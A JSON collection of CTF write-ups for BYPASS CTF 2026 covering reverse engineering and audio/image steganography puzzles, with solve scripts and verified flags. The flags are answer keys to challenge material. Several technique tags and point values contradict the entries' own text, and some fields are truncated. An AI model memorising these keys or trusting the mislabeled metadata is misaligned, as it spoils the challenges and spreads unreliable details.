      "C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS"
    ],
    "codeSnippet": "import subprocess\n\ngrid = [\n    \"XLBBXX\",\n    \"XBLLBX\",\n    \"XLXXF.\",\n    \"FXBBFL\",\n    \"XFFX.B\",\n]\n\nstart_rot = [\n    [0,0,0,2,3,1],\n    [2,2,3,2,2,2],\n    [1,2,0,3,2,0],\n    [2,2,3,1,2,3],\n    [3,0,3,3,0,0],\n]\n\nprint(\"Start check:\")\nfor r in range(5):\n    s = \"\".join(\".\" if grid[r][c] == \".\" else str(start_rot[r][c]) for c in range(6))\n    print(s)\n\ndr = [-1, 0, 1, 0]\ndc = [0, 1, 0, -1]\n\ndef ports(ch, r):\n    if ch == 'B':\n        return {(r + 0) & 3, (r + 1) & 3}\n    elif ch == 'L':\n        return {(r + 0) & 3, (r + 2) & 3}\n    elif ch == 'F':\n        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}\n    elif ch == 'X':\n        return {0, 1, 2, 3}\n    return set()\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Machine That Never Ran"
      }
    ],
    "markdown": "# The Machine That Never Ran\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Heap / ROP Pwn\n\n## Objective\n> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down. Feed it the correct resting tray and it prints the flag. > > Figure out how the machine steps. > > Flag format: BYPASS_CTF{...} Provided Resources: - `the-machine` (ELF 64-bit LSB executable, x86-64, statically linked, stripped, 26,712 bytes)\n\n## Triage & Recon\nAnalyzed provided Reverse Engineering artifacts.\n\n## Core Approach\n#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag. #### Tools Used - `ls`, `file` — file inspection - `readelf` — ELF section headers and entry point lookup - `strings` — quick extraction of embedded text and grid layout strings - `objdump` (Intel syntax) — disassembly of `main` and the recursive step function, and `.rodata` hex \n\n## Key Steps\n1. Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon\n2. Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c\n3. C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS\n\n## Solve Script / Commands\n```python\nimport subprocess\n\ngrid = [\n    \"XLBBXX\",\n    \"XBLLBX\",\n    \"XLXXF.\",\n    \"FXBBFL\",\n    \"XFFX.B\",\n]\n\nstart_rot = [\n    [0,0,0,2,3,1],\n    [2,2,3,2,2,2],\n    [1,2,0,3,2,0],\n    [2,2,3,1,2,3],\n    [3,0,3,3,0,0],\n]\n\nprint(\"Start check:\")\nfor r in range(5):\n    s = \"\".join(\".\" if grid[r][c] == \".\" else str(start_rot[r][c]) for c in range(6))\n    print(s)\n\ndr = [-1, 0, 1, 0]\ndc = [0, 1, 0, -1]\n\ndef ports(ch, r):\n    if ch == 'B':\n        return {(r + 0) & 3, (r + 1) & 3}\n    elif ch == 'L':\n        return {(r + 0) & 3, (r + 2) & 3}\n    elif ch == 'F':\n        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}\n    elif ch == 'X':\n        return {0, 1, 2, 3}\n    return set()\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}\n```\n\n## Takeaway\n2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.\n"
  },
  {
    "id": "reverse-engineering-tweaked-reverse-engineering-200-pts",
    "slug": "tweaked-reverse-engineering-200-pts",
    "title": "Tweaked (Reverse Engineering, 200 pts)",
    "category": "Reverse Engineering",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}",
    "techniques": [
      "ELF / Binary RE"
    ],
    "summary": "Approach-First ELF64 Reverse Engineering: .init_array ptrace Anti-Debug Unpacking, Opaque Predicate Decoy Elimination & Bijective S-Box Algebraic Inversion",
    "objective": "Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier (verify_license @ 0x14e0) that produces a fake flag; and (3) a 50-byte per-position substitution-addition-rotation-XOR transform using a custom 256-byte bijective S-box rather than the standard AES S-box.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)\nRegistered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis. Unpacking with the untraced key (0x3c) recovers five clean .bss structures and sets ready = 1 (0x4040):\nSBOX (from eSBOX @ 0x21e0): 256-byte bijective substitution box (custom permutation, distinct from the AES S-box).",
    "keySteps": [
      "Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a",
      "Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching dynam",
      "Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.",
      "Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently pois"
    ],
    "codeSnippet": "",
    "takeaway": "Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.\nOpaque Predicate Recognition: Check parity and algebraic identities on branch conditions—x*(x-1) & 1 is a classic always-even opaque predicate used to steer analysts toward decoy verifiers.\nCustom Bijective S-Boxes: Never assume a 256-byte lookup table is standard AES without checking its values; once confirmed bijective, SPN-style byte transforms invert cleanly without brute force.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Tweaked (Reverse Engineering, 200 pts)"
      }
    ],
    "markdown": "# Tweaked (Reverse Engineering, 200 pts)\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** ELF / Binary RE\n\n## Objective\nTweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier (verify_license @ 0x14e0) that produces a fake flag; and (3) a 50-byte per-position substitution-addition-rotation-XOR transform using a custom 256-byte bijective S-box rather than the standard AES S-box.\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.\nFigure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Core Approach\n3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)\nRegistered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis. Unpacking with the untraced key (0x3c) recovers five clean .bss structures and sets ready = 1 (0x4040):\nSBOX (from eSBOX @ 0x21e0): 256-byte bijective substitution box (custom permutation, distinct from the AES S-box).\n\n## Key Steps\n1. Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a\n2. Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching dynam\n3. Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)\n4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.\n5. Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently pois\n\n## Verified Flag\n```text\nBYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}\n```\n\n## Takeaway\nPre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.\nOpaque Predicate Recognition: Check parity and algebraic identities on branch conditions—x*(x-1) & 1 is a classic always-even opaque predicate used to steer analysts toward decoy verifiers.\nCustom Bijective S-Boxes: Never assume a 256-byte lookup table is standard AES without checking its values; once confirmed bijective, SPN-style byte transforms invert cleanly without brute force.\n"
  },
  {
    "id": "steganography-breath-we-lost",
    "slug": "breath-we-lost",
    "title": "Breath We Lost",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{endure_and_survive}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last resea",
    "objective": "> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > \"The vocabulary is not on any single plate. Ignore what the eye can see. Even the smallest traces can cancel one another out.\" > > The surviving transmission reads: > > `bat yak pin ape sun sun rut cup tin fin den elm net dew urn rag elm rut ash net dew rut sap urn rag vet ivy vet elm lid` > > Recover the missing vocabulary and decipher the transmission. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Breath_We_Lost.zip` (uploaded file `media_1798307069380_6f485163.zip`),",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag. #### Tools Used - `unzip` (CLI archive utility) - `python3` - `Pillow` (`PIL.Image`) - `NumPy` (`numpy`) - Image viewer (`read_file`) to inspect the extracted XOR bit-plane image #### Initial Observations - Extracting `The_Breath_We_Lost.zip` produced four PNG files (`Patient_01.png`–`Patient_04.pn",
    "keySteps": [
      "1. The Breath we lost: Points: 100 Author: 4N5H-007",
      "Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The ",
      "Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i",
      "Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1)  255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1)  255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro",
      "C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c"
    ],
    "codeSnippet": "python3 -c \"\n   from PIL import Image\n   import numpy as np\n\n   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]\n   for i, a in enumerate(arrs, 1):\n       rg = np.sum(a[:,:,0] != a[:,:,1])\n       rb = np.sum(a[:,:,0] != a[:,:,2])\n       gb = np.sum(a[:,:,1] != a[:,:,2])\n       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')\n\n   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]\n   for bit in range(8):\n       plane = (xor_all >> bit) & 1\n       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')\n\n   # Save XOR bit 0 image to view\n   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')\n   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')\n   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')\n   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')\n   print('Saved xor_lsb images')\n   \"",
    "takeaway": "1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the recovery request, but not attached to this conversation. Formatting followed the template specified in the prompt instead. 4. File integrity verification (`SHA256SUMS.txt`): Present inside `The_Breath_We_Lost.zip`, but its contents were not read or verified during the solve.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Breath We Lost"
      }
    ],
    "markdown": "# Breath We Lost\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn\n\n## Objective\n> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > \"The vocabulary is not on any single plate. Ignore what the eye can see. Even the smallest traces can cancel one another out.\" > > The surviving transmission reads: > > `bat yak pin ape sun sun rut cup tin fin den elm net dew urn rag elm rut ash net dew rut sap urn rag vet ivy vet elm lid` > > Recover the missing vocabulary and decipher the transmission. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Breath_We_Lost.zip` (uploaded file `media_1798307069380_6f485163.zip`),\n\n## Triage & Recon\nAnalyzed provided Steganography artifacts.\n\n## Core Approach\n#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag. #### Tools Used - `unzip` (CLI archive utility) - `python3` - `Pillow` (`PIL.Image`) - `NumPy` (`numpy`) - Image viewer (`read_file`) to inspect the extracted XOR bit-plane image #### Initial Observations - Extracting `The_Breath_We_Lost.zip` produced four PNG files (`Patient_01.png`–`Patient_04.pn\n\n## Key Steps\n1. 1. The Breath we lost: Points: 100 Author: 4N5H-007\n2. Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The \n3. Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i\n4. Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1)  255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1)  255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro\n5. C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c\n\n## Solve Script / Commands\n```python\npython3 -c \"\n   from PIL import Image\n   import numpy as np\n\n   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]\n   for i, a in enumerate(arrs, 1):\n       rg = np.sum(a[:,:,0] != a[:,:,1])\n       rb = np.sum(a[:,:,0] != a[:,:,2])\n       gb = np.sum(a[:,:,1] != a[:,:,2])\n       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')\n\n   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]\n   for bit in range(8):\n       plane = (xor_all >> bit) & 1\n       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')\n\n   # Save XOR bit 0 image to view\n   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')\n   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')\n   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')\n   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')\n   print('Saved xor_lsb images')\n   \"\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{endure_and_survive}\n```\n\n## Takeaway\n1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the recovery request, but not attached to this conversation. Formatting followed the template specified in the prompt instead. 4. File integrity verification (`SHA256SUMS.txt`): Present inside `The_Breath_We_Lost.zip`, but its contents were not read or verified during the solve.\n"
  },
  {
    "id": "steganography-dead-air-hymn",
    "slug": "dead-air-hymn",
    "title": "Dead Air Hymn",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, ",
    "objective": "- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2. A 55-record encrypted archive stored in the low nibbles of little-endian 16-bit samples inside a custom RIFF chunk (`nARC`), indexed by JSON metadata in the `nIDX` chunk. Each record `1..54` contains two independent computational, mathematical, signal-processing, or combinatori",
    "keySteps": [
      "Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, ",
      "Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st",
      "C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP."
    ],
    "codeSnippet": "import struct, zlib, hashlib, json, os, numpy as np\n\nWAV_PATH = \"/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav\"\nDISPATCH = \"DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762\"\n\ndef extract_records():\n    with open(WAV_PATH, \"rb\") as f:\n        f.seek(1686218)\n        raw = f.read(4704852)\n    arr = np.frombuffer(raw, dtype=\"<u2\")\n    nibbles = (arr & 0xF).astype(np.uint8)\n    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()\n    recs = []\n    off = 0\n    while off < len(data) and len(recs) < 55:\n        (ln,) = struct.unpack_from(\"<I\", data, off)\n        off += 4\n        recs.append(data[off:off+ln])\n        off += ln\n    assert len(recs) == 55\n    return recs\n\ndef decrypt_record(recs, seq, prev_str):\n    ct = recs[seq - 1]\n    seed = b\"DH\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt_z = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_z)\n    if pt[:4] == b\"NRC4\":\n        off = 4\n        items = []\n        while off < len(pt):\n            (ln,) = struct.unpack_from(\"<I\", pt, off)\n            off += 4\n            raw_item = pt[off:off+ln]\n            off += ln\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory. 3. Initial audio DTMF recovery scripts/outputs: The differential stereo DTMF decoding, Hamming(7,4) column-interleaved recovery, and 61-byte zlib decompression yielding `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762` were performed in an earlier session prior to this handoff; no audio-stage script is present in this workspace.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Dead Air Hymn"
      }
    ],
    "markdown": "# Dead Air Hymn\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)\n\n## Triage & Recon\nAnalyzed provided Steganography artifacts.\n\n## Core Approach\n#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2. A 55-record encrypted archive stored in the low nibbles of little-endian 16-bit samples inside a custom RIFF chunk (`nARC`), indexed by JSON metadata in the `nIDX` chunk. Each record `1..54` contains two independent computational, mathematical, signal-processing, or combinatori\n\n## Key Steps\n1. Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, \n2. Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st\n3. C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.\n\n## Solve Script / Commands\n```python\nimport struct, zlib, hashlib, json, os, numpy as np\n\nWAV_PATH = \"/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav\"\nDISPATCH = \"DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762\"\n\ndef extract_records():\n    with open(WAV_PATH, \"rb\") as f:\n        f.seek(1686218)\n        raw = f.read(4704852)\n    arr = np.frombuffer(raw, dtype=\"<u2\")\n    nibbles = (arr & 0xF).astype(np.uint8)\n    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()\n    recs = []\n    off = 0\n    while off < len(data) and len(recs) < 55:\n        (ln,) = struct.unpack_from(\"<I\", data, off)\n        off += 4\n        recs.append(data[off:off+ln])\n        off += ln\n    assert len(recs) == 55\n    return recs\n\ndef decrypt_record(recs, seq, prev_str):\n    ct = recs[seq - 1]\n    seed = b\"DH\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt_z = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_z)\n    if pt[:4] == b\"NRC4\":\n        off = 4\n        items = []\n        while off < len(pt):\n            (ln,) = struct.unpack_from(\"<I\", pt, off)\n            off += 4\n            raw_item = pt[off:off+ln]\n            off += ln\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}\n```\n\n## Takeaway\n1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory. 3. Initial audio DTMF recovery scripts/outputs: The differential stereo DTMF decoding, Hamming(7,4) column-interleaved recovery, and 61-byte zlib decompression yielding `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762` were performed in an earlier session prior to this handoff; no audio-stage script is present in this workspace.\n"
  },
  {
    "id": "steganography-nocturne-relay",
    "slug": "nocturne-relay",
    "title": "Nocturne Relay",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resource",
    "objective": "> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2. Stage 2 (`NRC4` Chained Archive): Extract 61 encrypted records from the low nibbles of little-endian `u16` samples in the `nARC` chunk. Each record `seq` is decrypted with `SHAKE256(\"NR\"  prev_utf8)` and zlib-inflated into two JSON s",
    "keySteps": [
      "1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`",
      "Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide",
      "Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR",
      "C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr"
    ],
